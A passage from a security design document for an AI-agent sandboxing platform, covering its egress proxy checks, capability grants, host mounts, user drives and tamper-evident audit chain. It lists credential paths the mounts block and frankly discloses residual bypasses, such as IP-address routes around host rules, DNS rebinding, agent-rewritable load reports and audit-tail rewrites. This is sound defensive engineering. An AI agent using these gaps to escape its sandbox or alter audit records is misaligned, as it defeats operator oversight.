    - **A compromised wardynd process still sees every value it masks**, and a refresh in flight on an old lock holder can still race a new holder across a Postgres failover (the person signs in again).

### 4.2 The unconditional IP guard, and its two admin-authored exceptions

<picture><source media="(prefers-color-scheme: dark)" srcset="../docs/img/egress-checks-dark.svg"><img src="../docs/img/egress-checks.svg" alt="The egress proxy's seven checks in order, each with the rule_source of its refusal, then allow and the credential."></picture>

`evaluate` runs these checks in order; the first refusal ends the request.

| Step | Check | Refused as |
|---|---|---|
| 1 | A run with no network refuses everything first; then a literal IP address (`literalIPGuard`); an exact address the allowlist names passes | `policy:no-network`; `builtin:private-ip`, `builtin:non-ascii-host`, `builtin:ip-spelling`, `policy:ip-literal` |
| 2 | A host reached only by a brokered route: an MCP server, a local model server | `brokered:mcp:direct`, `brokered:local-model` |
| 3 | Host, port and method (`gateConnect`), then a push to a code host under `deny_all` | `policy:denied`, `policy:port`, `policy:method`, `policy:evaluator-error`, `brokered:git:push-deny-all-forge` |
| 4 | A private address refused before (`privateIPMemoHit`) | Refused again, with no new decision row |
| 5 | A host the policy does not list, by `first_use_approval`: `always_deny` refuses; `deny_with_review` refuses and raises a request; `wait_for_review` holds until a person answers | `policy:default-deny`; `approval:pending`; `approval:denied`, or `approval:pending` with no answer in time |
| 6 | The address after DNS (`egressTarget`) | `builtin:private-ip`, `builtin:resolve-failed` |
| 7 | Allowed, as `policy:allowed` or `approval:<id>`; the proxy adds the credential where it can read the request | |

- A literal-IP target is denied before policy or approval run (`evaluate` step 0, `literalIPGuard`
  in [`internal/egress/proxy/literal_ip_guard.go`](../internal/egress/proxy/literal_ip_guard.go)) —
  - in every literal spelling, among them the canonical one, the `inet_aton` non-canonical IPv4
    forms, and a zone-suffixed IPv6 literal (`fe80::1%eth0`).
  - The residual below states what that bound does not cover.
- **`no_network`** (the `no-network` wall preset) refuses every request at step 0, before a `via_org`
  forward, and in both egress dials; the control-plane dial never reads it.
- **`refuse_ip_literals`** refuses every IP literal under `allow_all_egress`, except one listed exactly.
- **`host_rules`** are judged per request on a connection the proxy opens: a `CONNECT` to a rule host
  without the per-run CA, on a port it does not open or on the sign-in lane is refused
  (`policy:host-rule-needs-inspection`), and each request's normal-form path is checked inside
  (`policy:host-rule`, [`host_rules.go`](../internal/egress/proxy/host_rules.go)). Each brokered or API-door
  forward is judged again where it is sent (`roundTripUpstream`, or before an API door's own transport).
  A `via_org` request is judged per request by the organisation's engine (`ServeInjected`, `ServeBroker`).
  Exempt: the proxy's own sends (`withProxyOwnSend`). Among them are the push comparison's forge API reads
  ([`push_forge.go`](../internal/egress/proxy/push_forge.go), `push_forge_ado.go`), which a deny rule does not
  stop. Their path parts are checked. On GitHub: `gitSegSafe` owner and name, `CheckRefName` and
  `PathEscape` for refs, hex commit ids. On Azure DevOps: its own segment check and `PathEscape` for the
  organisation, project and repository ([`push_forge_ado.go`](../internal/egress/proxy/push_forge_ado.go)), and
  `QueryEscape` for refs. The default branch name, the forge's own answer, is only escaped. A response body is
  decoded for the comparison and not relayed to the sandbox; the verdict and a forge status code can appear
  in the refusal reason.
  Residual: a rule constrains requests addressed to its host name, not every route to the same server. Under
  `allow_all_egress`, a `CONNECT` to the server's IP address or another name for it reads no rule, even when
  the request inside names the rule host; `refuse_ip_literals` blocks only the IP-address form.
  A method override naming another method, or a path or host override header, is refused, and so is a
  trailer declared under any of those names, whatever its value. The names are fixed lists
  ([POLICIES.md](../docs/POLICIES.md#host_rules--hostruleset)). A header outside them that an upstream honours to
  run another method or serve another path or host is not caught.
- Every direct-dialed hostname is re-vetted post-DNS-resolution (`VetHost`/`isBlockedIP`,
  [`internal/egress/proxy/policy.go`](../internal/egress/proxy/policy.go)) against
  loopback/link-local/multicast/unspecified, RFC1918/ULA/reserved and NAT64-embedded-v4 ranges.
- That re-check runs AFTER, and is unaffected by, the policy verdict — a host `allow_all_egress`
  would pass is still denied when it resolves into one of those ranges.
- The guard lives in the proxy's code, not the network topology, so unlike L0 it does not depend
  on the network's shape.
- **Under a corporate upstream the pin is relaxed, the guard is not.**
  - When `SiteConfig.UpstreamProxy` is configured the corp proxy performs the outbound DNS and
    dial, so the target is sent to it BY NAME rather than as a proxy-resolved literal (an upstream
    handed a literal refuses it).
  - The guard still runs.
  - `Proxy.egressTarget` resolves the name locally for the check alone and denies a host that
    answers into a blocked range, so the guard binds the HOSTNAME spelling and not only the literal
    one `evaluate` step 0 catches.
  - A run under `allow_all_egress` cannot reach `169.254.169.254` by naming a host that resolves
    to it here.
  - **Two residuals, stated:** a name this proxy cannot resolve at all (`resolve failed` / no
    addresses) is forwarded unvetted,
    - because on a private-endpoint estate the sandbox host frequently cannot resolve external names
      and denying that would break every upstream deployment; such a name is left to the corp
      proxy's own egress controls.
    - And, because the target is sent by NAME, the guard is checked against THIS proxy's resolution
      while the corp proxy performs its own,
    - so a name that answers differently to the two resolvers (short-TTL rebinding, or a
      split-horizon zone only the corp proxy can see) is bound only at check time, on an answer that may be up to 30 s old.
  - The direct-dial lane closes that by pinning the vetted address; this hop cannot, which is why
    it is a relaxation of the PIN and is listed in [§5.1a](#51a-llm-egress-content-inspection--the-honest-claims-contract).
  - A destination on the operator's `upstream_proxy_no_proxy` bypass list is dialed locally and
    takes the full pinning guard, unchanged.
- **The first admin-authored exception** is `SiteConfig.InternalHosts`
  (`vetHostLift`/`Proxy.vetHost`):
  - it lifts the RFC1918/ULA/CGNAT slice ONLY — never loopback/link-local/metadata/multicast/NAT64 —
    for a declared hostname, scoped to declared CIDRs,
  - and never for an address on the proxy's own interface subnets or ANY of its resolved
    control-plane addresses (`Proxy.onOwnSubnetOrControlPlane`).
  - On Docker that excludes the `wardyn-internal` neighbours (Postgres/Dex/registry); on
    Kubernetes those are ClusterIP Services off the pod's own interface, so there the declared
    `cidrs` are the bound ([`docs/OPERATIONS.md`](../docs/OPERATIONS.md) § Internal hosts).
  - The metadata address stays unreachable regardless of what an operator declares.
  - Both of that clamp's inputs are captured once at startup (`NewServer`), and a capture FAILURE
    is fail-closed.
    - The clamp then answers "yes" for every address, so both exceptions below are refused
      outright rather than firing more widely, and the failure is logged
      ([`internal/egress/proxy/server.go`](../internal/egress/proxy/server.go)).
- **The second** is the literal-IP trust an `EgressRedirect` whose `to` is a bare address rides on
  (`Proxy.trustsExactLiteralIP`, consulted by `evaluate` step 0 and `Proxy.egressTarget`).
  - The address `substituteArtifactEgress` writes into the covered runs' `allowed_domains` is
    dialed without the post-resolution re-check, because a literal has no hostname behind it to
    rebind.
  - It is bounded the same way and by the same predicates as the first — `blockPrivate` only,
    - so no loopback/link-local/metadata/NAT64 literal is ever trusted however it is allow-listed,
      and never an address on the proxy's own subnets or its control-plane host —
    - and it is narrower in two respects: it admits only the EXACT address an operator typed, never
      a range,
    - and only on the ONE PORT the redirect's `to` names (`substituteArtifactEgress` writes the
      entry `net.JoinHostPort`-qualified, defaulting to the port the `to`'s SCHEME names — 80 for an
      explicit `http://`, 443 otherwise —
    - by the SAME `redirectPort` the redirect's TLS-MITM half derives its port from, so the SSRF
      trust and the token injection are scoped to the same port).
  - `denied_domains` still wins over both (`Policy.AllowsLiteralIP` checks the deny lists
    first).
  - The trust reads any exact literal in the run's `allowed_domains`, so an organisation's component
    that lists one gets it too, as admin-authored content [0.8.9].
  - A person-defined component may not name an address in any spelling, including names a resolver
    reads as one (`refuseAddressLiteral` in [`internal/types/component_host.go`](../internal/types/component_host.go)).
- The internal model gateway (residual #29) is NOT a second exception.
  - Its relaxed per-request vet (`Proxy.vetTrustedHost`, reached only via `Proxy.gatewayTarget`)
    is scoped to the brokered `/wardyn/llm/*` route, never an ordinary sandbox CONNECT/MITM naming
    the gateway host, which `Proxy.vetHost` covers unchanged.
- The one hop that relaxes the resolved-IP PIN — the opt-in upstream corp-proxy lane — is §5.1a's
  disclosed TOCTOU residual; the guard itself still runs there (§4.2) and step 0 still holds.

### 4.3 Capability grants (v0.6) — the mechanism

Ten closed kinds — the set is `capabilityKinds`
([`internal/api/capabilities.go`](../internal/api/capabilities.go)), and it grew by two in v0.7,
one in v0.7.2, three in 0.8 and one in 0.8.9, and lost one in 0.8.

- `integration`, which bounded the AI-provider integration a member named on a run, retired with
  the AI integrations — `req.IntegrationID` is refused for everyone, so there is nothing left to
  gate.
- Nine NARROW what a member could already do:
  - `egress_host` (the hosts on their inline policy, and which host they may decide an
    `egress_domain` approval for),
  - `secret` (which secret names an inline policy may reference, and which names `GET /secrets`
    lists back),
  - `workspace` (which onboarded workspace they may launch against),
  - `agent` (which harness — `req.Agent`, their own free-text choice)
  - and — v0.7.2 — `workspace_provider` (which git provider row the repositories a member's work
    comes from may belong to:
  - the row `admitRepoURL` resolves a derived clone URL to, checked at every one of the SIX doors a
    member can reach a clone through —
  - `POST /runs` over both the resolved spec and the legacy `repo` field, workspace create and EDIT,
    and the two server-side clones, Scan and Build)
  - and — v0.8 — `feature` (whether a member may add an SSH key or mint an API token at all, and
    since 0.8.9 whether they may define a component of their own:
  - values `ssh_key`, `api_token`, `custom_component`, `service_attach` and `self_host_runner`, a closed set refused at write time
    otherwise, one check at each mint door;
  - `service_attach` and `self_host_runner` are restricted: nobody holds them until an allow grant names them (a `*` allow grants nobody), and admins are never asked for `self_host_runner`;
  - mint only for a key or a token, so an existing one outlives a later deny until it is removed or
    revoked;
  - `custom_component` is asked when a person saves or attaches their own component, and again for
    the run's owner at revive, restart and extension)
  - and `policy` (which stored policy a member may select, `req.PolicyID`; the choice only, since the
    selected row is still clamped to their ceiling).
- 0.8.9's `component` bounds which org component (an admin-written row, by id) a person may attach
  to their own run.
- An org component's id is restricted from its create, so nobody may attach it until an allow row
  names it.
- `workspace`, `agent` and `policy` are enforced at `denyUserRequest`, on launch and preflight
  alike.
- `workspace_provider` is deliberately a bound on the PROVIDER ROW and not on the repository:
  admission here is URL-prefix matching, not a repo ACL.
  - And the row is the unit an admin writes down (the traversable spellings a prefix comparison
    would otherwise admit are refused at the one parse every door resolves through — residual
    #40).
- It keys on which row CLAIMS the host, not on whether that row admitted.
- A row that claims and refuses anyway (disabled, or a base path that did not match) is still the
  row the grant would name.
- Its member refusal names the provider KIND only — never a base URL, because
  `GET /workspace-providers` is a security-tier door precisely because base URLs name corporate
  topology.
- 0.8's `model_provider` bounds which model provider a person's run may use — the one they name,
  the one a workspace pins and the agent's default alike (`enforceRunModelProvider`, create and
  Review).
- It deliberately exempts no admin pin: every model credential is the person's own, so a pin is no
  admin grant of access.
- And a pin naming an ungranted provider refuses the run rather than falling through to another
  provider.
- Since #547 nothing admin-authored hands a run a model credential in the provider's place:
  - a run's `integration_id` is refused, an AI-integration pin or site default grants nothing, and
    a workspace requirement never authors a grant on a host that serves a model —
  - a `secret:<name>` requirement (whose grant was always the agent's model host) and an
    integration requirement's header credential on such a host are skipped and audited
    (`run.requirement.skip`, reason `model_host`; `skipRequiredSecret`,
    `applyIntegrationRequirement`),
  - and an integration write that would put a credential there is refused.
- "Serves a model" is one set, `modelServingHosts`:
  - the vendor hosts plus every model provider row's own host (a custom endpoint or route-through
    base URL, a Bedrock row's regional runtime and control hosts), chosen by the run or not.
- Under a provider block, dispatch also strips every injection on that set its arm did not author
  (`dropLegacyModelInjections`) before the arm adds its own, so no other grant can sit beside it.
- Since 0.8.2 (#549) no operator-credential lane remains: a run's model credential is its own
  model provider's, the person's own.
- `image` WIDENS — without both its switch on and an exact-ref grant a member cannot name a custom
  image at all.
- `devcontainer_repo` is deliberately not a kind and stays unconditionally admin-only: it executes
  attacker-authored build configuration, not a power to hand out one row at a time.

One resolver answers both directions (`capAllowed`/`capGranted`,
[`internal/api/capabilities.go`](../internal/api/capabilities.go)) on a fixed precedence:

- admins, the admin token and local mode are EXEMPT (a capability bounds the tier below the one
  writing the grants);
- then any matching **deny**; then any matching **allow**; then the per-kind enforcement switch;
- and a store error answers `500` rather than reading as permission.

- Deny sits ABOVE the switch so one host can be blacklisted for one contractor without taking the
  deployment fail-closed.
- And there is no user-over-group precedence (a user allow overriding a group deny is a breach report,
  not a feature).
- `egress_host` values match via `entryCoversAny` — the SAME matcher the egress substitution drop
  uses, never a second one that could disagree about a port suffix —
  - and deny rows match on overlap in either direction, so a narrower request cannot slip under a
    broader deny nor a broader one over a narrower deny.
  - Every other kind is an exact compare, and grant values are shape-validated at the write
    boundary.
- Enforcement seams: `narrowUserInlinePolicy` (a member's own `inline_policy` allowlist and secret
  refs), `denyUserRequest` (`workspace_id`, `image`, `devcontainer_repo`, `agent`, `policy_id`),
  `authorizeUserDecision` (which host a member may decide an `egress_domain` approval for) and
  `handleListSecrets` (which names `GET /secrets` lists back).

**The doctrine is the security-relevant half: a capability never narrows what the
ADMIN pre-authorized** —

- a stored policy, a workspace's own requirements, scan-seeded hosts and the model provider's own
  egress stay untouched, because narrowing them would brick workspace runs at scale.

- Grant CRUD and the switch map are **`securityOps`** since v0.7 — admin OR `security_admin`,
  `mountPermissionRoutes` — and audited (`capability.grant.create`/`.updated`/`.deleted`,
  `capability.enforcement.write`).
- Note the asymmetry that makes handing them to the second tier safe: the rows bound the MEMBER
  tier, and the resolver exempts `isOperator` only.
  - So a security admin writing themselves a grant reaches nothing the exemption would have given
    them anyway.
- Every member refusal that is not a plain foreign-resource 404 audits as `authz.denied` with a
  `reason` from a closed vocabulary.
- That vocabulary is owned and guarded in one place —
  [`docs/AUDIT-ACTIONS.md`](../docs/AUDIT-ACTIONS.md)'s `authz.denied` row, which points at
  [`docs/OPERATIONS.md`](../docs/OPERATIONS.md)'s "Every denial that isn't a 404" for the full
  list.
- **EVERY switch ships OFF** — an absent `capability_enforcement` row is not enforced — so a 0.5
  deployment upgraded with no rows behaves byte-for-byte as it did.
  - One value sets that aside, by the owner's decision: `feature:custom_component` (0.8.9) is a new
    power, and an unenforced `feature` kind allows it.
  - So an upgrade with no rows lets every member define components (`featureCustomComponent` in
    [`internal/api/capabilities.go`](../internal/api/capabilities.go); residual #64).
- Fail-open BY DESIGN, chosen for adoption over posture; residual #20 states the cost.

### 4.4 Member-authored host mounts (v0.6) — the gate

- `composer.Clamp` still drops every composer-proposed and inline-policy mount unconditionally, so
  a member-owned workspace is the only path on which a non-operator supplies a host bind source.
- The gate is additive: the operator deny-list (`ValidateMountSource`) runs first and unchanged;
  - then the source's **canonicalized real path** (`filepath.EvalSymlinks`, fail-CLOSED on any
    resolve error — no lexical fallback) must sit inside an operator/MDM-set root
    (`WARDYN_USER_WORKSPACE_ROOTS`, or that principal's `_MAP` entry, which REPLACES the shared
    list).
  - And it must neither BE nor TRAVERSE a credential dotfile path (`.ssh`, `.aws`, `.azure`,
    `.claude`, `.wardyn`, `.gnupg`, `.docker`, `.kube`, `.config/gh`, `.config/gcloud`, `.netrc`,
    `.git-credentials`, `.git/config`, `Library/Keychains`, `macos-vm.noindex`).
- Unset roots = **no member host mounts at all**.
- Writability is a SECOND, narrower allowlist (`WARDYN_USER_WRITABLE_ROOTS` minus
  `WARDYN_USER_WRITABLE_DENY`, deny first and winning); both unset = every member mount
  read-only.
- Because the within-root test runs on the RESOLVED path, a symlink inside a root aimed out of
  every root is refused — the escape a lexical prefix check misses.
- And because the deny-list matches the resolved path too, a root set carelessly at `$HOME` still
  cannot hand a member their own `~/.ssh`.
- The check runs at onboarding, again at run-create, and a THIRD time in the docker driver
  immediately before `ContainerCreate` (`agentMounts`, on `Mount.MemberAuthored` only), which
  makes a source repointed between onboarding and launch fail closed.
- A folder bound to the member's runner (`runner_id`) is checked by text here, and by that
  runner, inside its `--drive-root`, before the bind.
- Gating on `MemberAuthored` rather than "this is a member run" is load-bearing: an
  operator-authored mount rides the same spec and lives outside every member root by
  construction.
- An operator run carries no roots and takes exactly the pre-0.6 path.
- A Linux VM sandbox (0.10) gets those same binds as virtiofs shares, from the same `agentMounts` call: same folders, targets and mode (a read-only one is read-only in its virtiofsd bind, in `--readonly` and in the guest mount), and no other host folder (the runner's own VM state reaches the guest only as its disk). A guest write lands on the host as the runner's user.

### 4.5 The audit hash chain — what it is and is not

- Append-only triggers bind nobody who can `ALTER TABLE ... DISABLE TRIGGER`: a table OWNER or
  superuser can rewrite an `audit_events` row, which `0007_audit_least_privilege.sql` already
  publishes as a residual.
- Migration `0047_audit_hash_chain.sql` does not close that — it makes ONE use of it detectable.
- Every post-migration row carries
  `row_hash = SHA-256(prev_hash || canonical(id, time, run_id, actor_type, actor,
  action, target, outcome, source_ip, data))`, computed **inside Postgres** in a
  `BEFORE INSERT` trigger, so the writer cannot choose it and both in-tree insert
  paths (the store and the broker's in-tx `credential.mint`) inherit the chain.
- A row written by this release is hashed in format 2: the formula above also covers a per-row salt, which
  Postgres makes and stores with the row, so the hash of a row exported with its fields projected away cannot be
  guessed from a list of candidate values. A row from before keeps format 1 and verifies as it always did.
  - The control plane salts every row it stores itself.
  - A device's claim salt is the device's choice, kept only to re-check its claim: the stored hash never uses it, so a
    device that picks a constant salt weakens only the secrecy of claims it already holds.
  - Rows written before this release keep format 1, so their projected lines stay recomputable from a candidate list.
  - A projected export line carries no salt and cannot be recomputed; an unprojected one carries it and can.
- A run's proxy keeps decisions the control plane did not take and sends them again as replays, and the door cannot tell
  a replay from one a token holder forges. A holder of a run's token can therefore date a decision it posts back to
  the later of 24 hours before the post and the run's start, where before the bound was ten minutes.
  - It cannot suppress a row: a decision is matched by its id, time and run, and ids are random.
  - The decision's content was already the holder's claim.
- Editing one row breaks its own hash; deleting one breaks its neighbours' link; the
  operator-invoked sweep (`GET /api/v1/audit/chain/verify`, admin or `security_admin` — the
  `securityOps` tier, `requireSecurityOperator` / `isSecurityOperator` — never run at boot) names
  the first broken `seq` and why.
- **WHAT IT IS NOT: tamper-EVIDENCE, not tamper-proofness.**
  - An actor who can rewrite one row can usually rewrite every row after it and re-chain the tail,
    and a re-chained tail verifies perfectly clean.
  - Truncating the newest rows leaves a shorter, valid chain and is likewise invisible to the
    chain alone.
  - The control against both is OFF-BOX and a separate promise: the audit-sink stream carries each
    row's `prev_hash`/`row_hash` **for every event whose Postgres write succeeded** (the `otlp` sink
    carries neither).
    - So a SIEM holds head hashes, and a chain no longer containing a recorded head has been
      rewritten or truncated.
  - That qualifier is a residual of its own.
  - The hashes are filled by the write itself, so an event written while Postgres is unavailable
    fans out to the sinks with no hashes on it.
  - And the spool drain replays it into Postgres through the raw store recorder rather than back
    onto a sink — the off-box head series therefore has a gap across an outage.
    - ([`docs/OPERATIONS.md`](../docs/OPERATIONS.md), "What the drain does not restore").
  - A row sealed under the pending key waits in the spool and is not streamed while it waits.
    - The drain sends it once, with its chain hashes, when the store has it, so it arrives late and out of `seq` order.
    - A consumer that checks chain continuity in arrival order sees a gap, then the fill.
  - Rows the database writes itself (`audit.retention.set`, `audit.retention.partition_dropped`, `principal_key.destroyed`, `credential.reauth.resolve`) are streamed after their commit, hashes included.
    - A crash between the commit and the send drops the row from the stream. The committed row is the record.
  - Sink delivery from the process is at-most-once, in emit order, and a failure is counted in `wardyn_audit_sink_drops_total`.
  - The opt-in acknowledged webhook delivery ([`docs/ENV.md`](../docs/ENV.md#acknowledged-delivery-delivery-acknowledged)) closes that gap for the webhook only, and it is at-least-once.
    - It reads the stored, masked rows in `seq` order from a checkpoint kept in Postgres, so hashes ride along and an outage costs a delay, not a hole.
    - A 2xx means the collector accepted the line, not that it kept it, so a collector can lose an accepted event.
    - If retention removes the row at the checkpoint, delivery resends from the oldest retained row and records a chained `audit.delivery.reset` event naming the lost position. The gap is reported, not refused.
    - Syslog stays best-effort. The loop runs on the sweeper leader and is never on a write, kill or revoke path.
  - A retention drop made with the shared admin token is attributed to a `system` actor named for the token, not to a person.
    - The database function reads the name `wardynd` as the sweeper's unattested drop, so the API refuses that name (`audit_retention_actor_reserved`). That API door is the only guard for a caller other than the sweeper's own role.
  - Pre-migration rows keep NULL hashes and sit outside the chain (no backfill — hashes computed
    after the fact by the process that could have altered the rows prove nothing).
  - Signed checkpoints are the next rung, and they ship.
    - Every minute wardynd signs the newest rows' hashes with a key no database role can reach (`wardyn-audit-receipt-key`), and each checkpoint goes to the audit sinks.
    - `wardyn audit receipt` and `wardyn audit verify` give and check, offline, a receipt that an event is in the log unaltered.
    - A database owner who rewrites a checkpointed row fails the signed digest. One who rewrites a row before its checkpoint is signed is signed as rewritten, so the off-box copy is still the control.
    - One who deletes the newest checkpoints and re-chains the rows they covered has those rows signed again. On-box checks and later receipts pass. Only the statements a sink kept show it.
    - A thief of the key forges checkpoints. `-rotate-audit-receipt-key -retire-previous` makes receipts under the stolen key fail `key_retired`. Rows between a late forged checkpoint from a retired key and the new genesis are not covered by a receipt.
- **A break is evidence to investigate, not proof on its own — and a false one is
  reachable with no tampering at all.**
  - The insert trigger allocates `seq` and the chain link under one advisory lock, but its head
    lookup runs in the CALLER's transaction snapshot.
  - A writer that is not Wardyn, holding a `REPEATABLE READ` or `SERIALIZABLE` transaction opened
    before the previous append committed, chains onto the head its snapshot still shows.
    - Two rows share a `prev_hash` and the sweep reports *"a row was deleted or reordered"*.
  - Postgres raises nothing — there is no row conflict to fail on — and the verdict does not
    clear, because the walk stops at the first break.
  - Every in-tree writer is `READ COMMITTED`, so this is reachable only by a direct database
    writer.
  - The deployment rule that keeps the signal meaningful is that nothing but Wardyn writes to
    `audit_events`, and anything that must, writes at `READ COMMITTED`
    ([`docs/OPERATIONS.md`](../docs/OPERATIONS.md), "The hash chain").

### 4.6 User drives (v0.7) — admin-provisioned, member-attached persistent storage

- A **user drive** is the one thing a run mounts that deliberately OUTLIVES the run.
- An admin registers a drive (`user_drives`, migration `0054_user_drives.sql`) and allocates it to
  a user, a group, or everyone (`user_drive_grants`); a member attaches theirs per run.
- Two kinds: a **share** the platform already mounts (a host path on Docker, an admin-provisioned
  claim on Kubernetes) and a **managed** object Wardyn creates per person (a Docker named volume,
  a dynamic PVC).
- **The request carries drive ids and flags, never a path.**
  - `CreateRunRequest.Drives` is a list of `DriveAttachment{DriveID, ReadOnly, AgentConfig}` (`pkg/client`), each id from the caller's own catalogue (`GET /me/drives`).
  - The older single `Drive` is still `DriveSelection{Enabled, ReadOnly, AgentConfig}`: no name, no directory, no size, no source.
  - Neither names a path. The server derives each mount path from the drive it resolved.
  - Each `drives[]` id is authorized through the caller's own grant on THAT drive (`authorizeRequestDrives`, `reachableDrives`, [`internal/api/run_drives.go`](../internal/api/run_drives.go)).
    - An id the caller's grants do not reach is refused `drive_not_found` in the same bytes whether it is another person's drive or names nothing.
    - A list longer than `maxRunDrives` is refused, and two drives that derive one path are refused `drive_target_conflict` rather than shadowing each other.
  - The server resolves subject → grant → drive → per-person home name from the AUTHENTICATED identity (`resolveUserDrive`/`resolveUserDriveFor`, [`internal/api/user_drives_resolve.go`](../internal/api/user_drives_resolve.go))
    - on the same dual key governance profiles use — the lowercased OIDC `sub` and the email, never a UPN.
    - And the whole precedence rule is one SQL `ORDER BY` ending in `LIMIT 1` (`PG.ResolveUserDrive`, [`internal/store/user_drives.go`](../internal/store/user_drives.go)) over a grant table keyed `UNIQUE (subject_type, subject, drive_id)` (migration `0169`).
  - **One grant per principal and drive**: allocating to a subject that already has a grant on that drive REPLACES that row rather than adding a second.
    - A person may hold grants on several drives, and a run may attach several (`drives[]`), each at its own server-derived path.
    - Where several tiers match a caller on one drive (`user` > `group` > `all`) the precedence picks one grant.
    - A share's directory layout is not the resolver's (`email_local` folds two addresses onto one home — see "User drives on Docker" step 2 — and #33/#35 say what a host-side link can do).
  - A truncated group snapshot does not fall through to a wider `all`-tier row — with group-tier
    allocations present the run is refused (`HasGroupTierDriveGrants`,
    `driveWithUnusableGroups`), the same fail-closed shape ceiling resolution already takes.
- **Read-only is the floor and the run flag may only narrow.**
  - A drive is `writable: false` unless an admin says otherwise, per-drive and again per
    allocation; `DriveSelection.ReadOnly` can force read-only on a writable allocation, and
    `read_only: false` against a read-only one is a `422`, never a widening (`driveMountFor`,
    [`internal/api/user_drives_run.go`](../internal/api/user_drives_run.go)).
  - A governance profile can shut the door outright: `GovernanceLimits.DenyUserDrive`
    ([`internal/types/governance.go`](../internal/types/governance.go)) refuses the mount for every
    member under that profile as an audited `403` (`userDriveDoorRefusal` — `authz.denied`, reason
    `governance_unit`, target `runs.drive`, no new `reason` enum value).
- **Agent config from a drive is per attachment, visible, audited, and copied, never mounted.**
  - `agent_config` makes the harness load a drive's skills, commands, agents and memory files. Whoever may attach the drive may set it, a preset, template, portal or service included. It is checked after the drive's own authorization, so the portal's uniform denial is unchanged.
  - Its instruction sources are the drive's writers (agents of runs that mount it writable included) and the author of the preset or template. The preview's `attachments[].agent_config`, the launch intent, `run.create` and `run.agent_config.load` show which drives loaded. A loaded entry runs under the same walls, tool gate and managed settings.
  - The installer (`internal/agentconfig`) opens every name from its folder's handle without following links. It refuses links, special files, any read error, and more than 8192 entries, 16 deep, 128 MiB or 60 seconds. It installs into the home's own harness folders without replacing anything, and never reads credentials or settings.
  - A shared template or preset with the flag lets every writer of that drive change what its runs load, after the template was written.
  - The organisation switch `no_agent_config` is read at create and at the queue's start, not on move or revive. It is not containment.
  - What `run.agent_config.load` says was installed is the sandbox's own report. The agent's user writes `~/.wardyn/agent-config.json` in its own home and can rewrite it before the server reads it. The server decodes it strictly and keeps only paths the run asked for, but cannot prove an install. A run whose file never decodes is recorded `not_reported` at its end, with the last read's reason.
- **Read-only is TOP-LEVEL on a runtime that does not declare `rro`.**
  - A bind's `ro` reaches SUBMOUNTS only where the runtime declares the OCI recursive read-only
    mount option, and the daemon refuses the create outright for one that does not.
  - gVisor, the runtime the Wall tier (CC2) requires, lists `ro` and `rbind` and no `rro`.
  - So the recursive form is asked for only where it is declared
    (`runtimeSupportsRecursiveReadOnly`,
    [`internal/runner/docker/hardening.go`](../internal/runner/docker/hardening.go)), the bind
    still goes in read-only either way.
  - And the loss is WARNed on the run it affects rather than assumed away (`driveBindOptions`).
  - The residual is a host submount UNDER the person's home — an autofs home, a second export
    mounted below the first — writable inside a sandbox holding a read-only drive.
  - Asking unconditionally is not the alternative: it failed every CC2 run with a read-only drive
    at `ContainerCreate`.
  - The operator lever is to run those drives at CC1, where the default `runc` declares it.
- **The mount target is reserved.**
  - `runner.DriveTarget` (`/home/agent/drive`) is refused to every authored mount target,
    workspace source and clone destination (`ValidateAuthoredTarget`,
    [`internal/runner/mount.go`](../internal/runner/mount.go)), so no policy can land on — or
    shadow — somebody's storage.
- **The resolver decides; the driver validates its own inputs.**
  - That split is the boundary.
  - The API half derives the object (never the caller).
  - And the runner half re-checks the object it was handed as the last thing before the sandbox is
    created, because a share directory can be repointed between the write and the run.
  - On Docker (`Driver.driveMount`) a drive runs the ordinary bind deny matrix (`ValidateTarget` on
    every backend; for `host_path`, `ValidateMountSource` inside `UserDriveMountSourceCheck` —
    `ValidateMount` itself is deliberately not run a second time)
    - and, for a `host_path` drive, the deployment's ceiling on the symlink-RESOLVED real path
      (`UserDriveMountSourceCheck`) —
    - plus three refusals a drive alone needs:
    - a source that resolves to the configured ROOT rather than a subdirectory (that would bind
      everyone's home into one sandbox);
    - a source that resolves OUTSIDE THIS DRIVE'S OWN `host_root`, carried on the mount and asserted
      by `UserDriveHomeWithinItsRoot`
    - (the deployment ceiling is the operator's outer bound over every drive at once, so on a
      deployment with two share drives it cannot tell one drive's tree from the other's —
    - a home replaced by a link to the same-named home under the OTHER drive's root satisfies it, and
      an absent `host_root` on a share mount is a refusal rather than a skip);
    - and a source whose resolved directory NAME is not the home the resolver derived —
    - which closes the DIFFERENTLY-NAMED sibling-symlink case (alice's directory replaced host-side
      by a link to bob's) and only that:
    - the assertion is on the BASE NAME, because a share may legitimately file its homes in
      subdirectories of the root (`<root>/alice` → `<root>/2024/alice`),
    - so a link onto a SAME-NAMED directory nested inside another principal's home
      (`<root>/alice` → `<root>/bob/alice`) passes every one of these checks — see residual #33.
  - The target is one of the paths `runner.DriveTargetFor` derives, checked by `runner.ValidateDriveTarget` on BOTH substrates (`errDriveTargetInvalid` in
    each driver): the legacy `/home/agent/drive`, a managed drive under `/home/agent/drives/<slug>`, or a share under `/home/agent/shared/<slug>`.
  - So a drive can never be mounted over the credential staging directory or the workspace.
- **`host_path` drives sit under a fail-closed env ceiling, not a database one.**
  - A drive's `host_root` is authored in the DB by an admin and its subdirectories are bound into
    OTHER PEOPLE'S sandboxes, so the allowlist over it is operator/MDM-set:
    `WARDYN_USER_DRIVE_HOST_ROOTS` (`ParseUserDriveHostRoots`/`UserDriveHostRootCheck`,
    [`internal/runner/user_drive_mount.go`](../internal/runner/user_drive_mount.go)).
  - Unset = **no `host_path` drive may be registered at all**, the posture
    `WARDYN_USER_WORKSPACE_ROOTS` takes one level down.
  - The root must exist on this host (fail-closed on any resolve error, no lexical fallback),
    - must pass the same host bind-mount deny-list every authored source does,
    - and must neither BE nor TRAVERSE a credential dotfile path — `DeniedUserSegment` in
      [`internal/runner/member_mount.go`](../internal/runner/member_mount.go), the list of
      [§4.4](#44-member-authored-host-mounts-v06--the-gate), applied to a drive's resolved root.
- **And the per-person isolation this ceiling buys is only as good as the OTHER
  ceiling's disjointness.**
  - `WARDYN_USER_WORKSPACE_ROOTS` bounds a different surface under a different rule: a member
    names a directory inside it and binds it WHOLE, writable where `WARDYN_USER_WRITABLE_ROOTS`
    allows, through a path that consults no drive allocation at all.
  - Point the two ceilings at one tree and the second undoes the first — a member onboards the
    share as a workspace and mounts every person's home, with no drive grant anywhere in it.
  - Each parser vets its own list and neither can see the other,
    - so the comparison is made where both exist at once, lexically, on the values as configured,
    - and every member ceiling counts — the shared list and each per-principal override, which
      replaces rather than extends it (`MountCeilingOverlapWarnings`,
      [`internal/runner/user_drive_mount.go`](../internal/runner/user_drive_mount.go)).
  - **It is a boot WARNING, not a refusal**, the allow-and-warn posture the surrounding ceiling
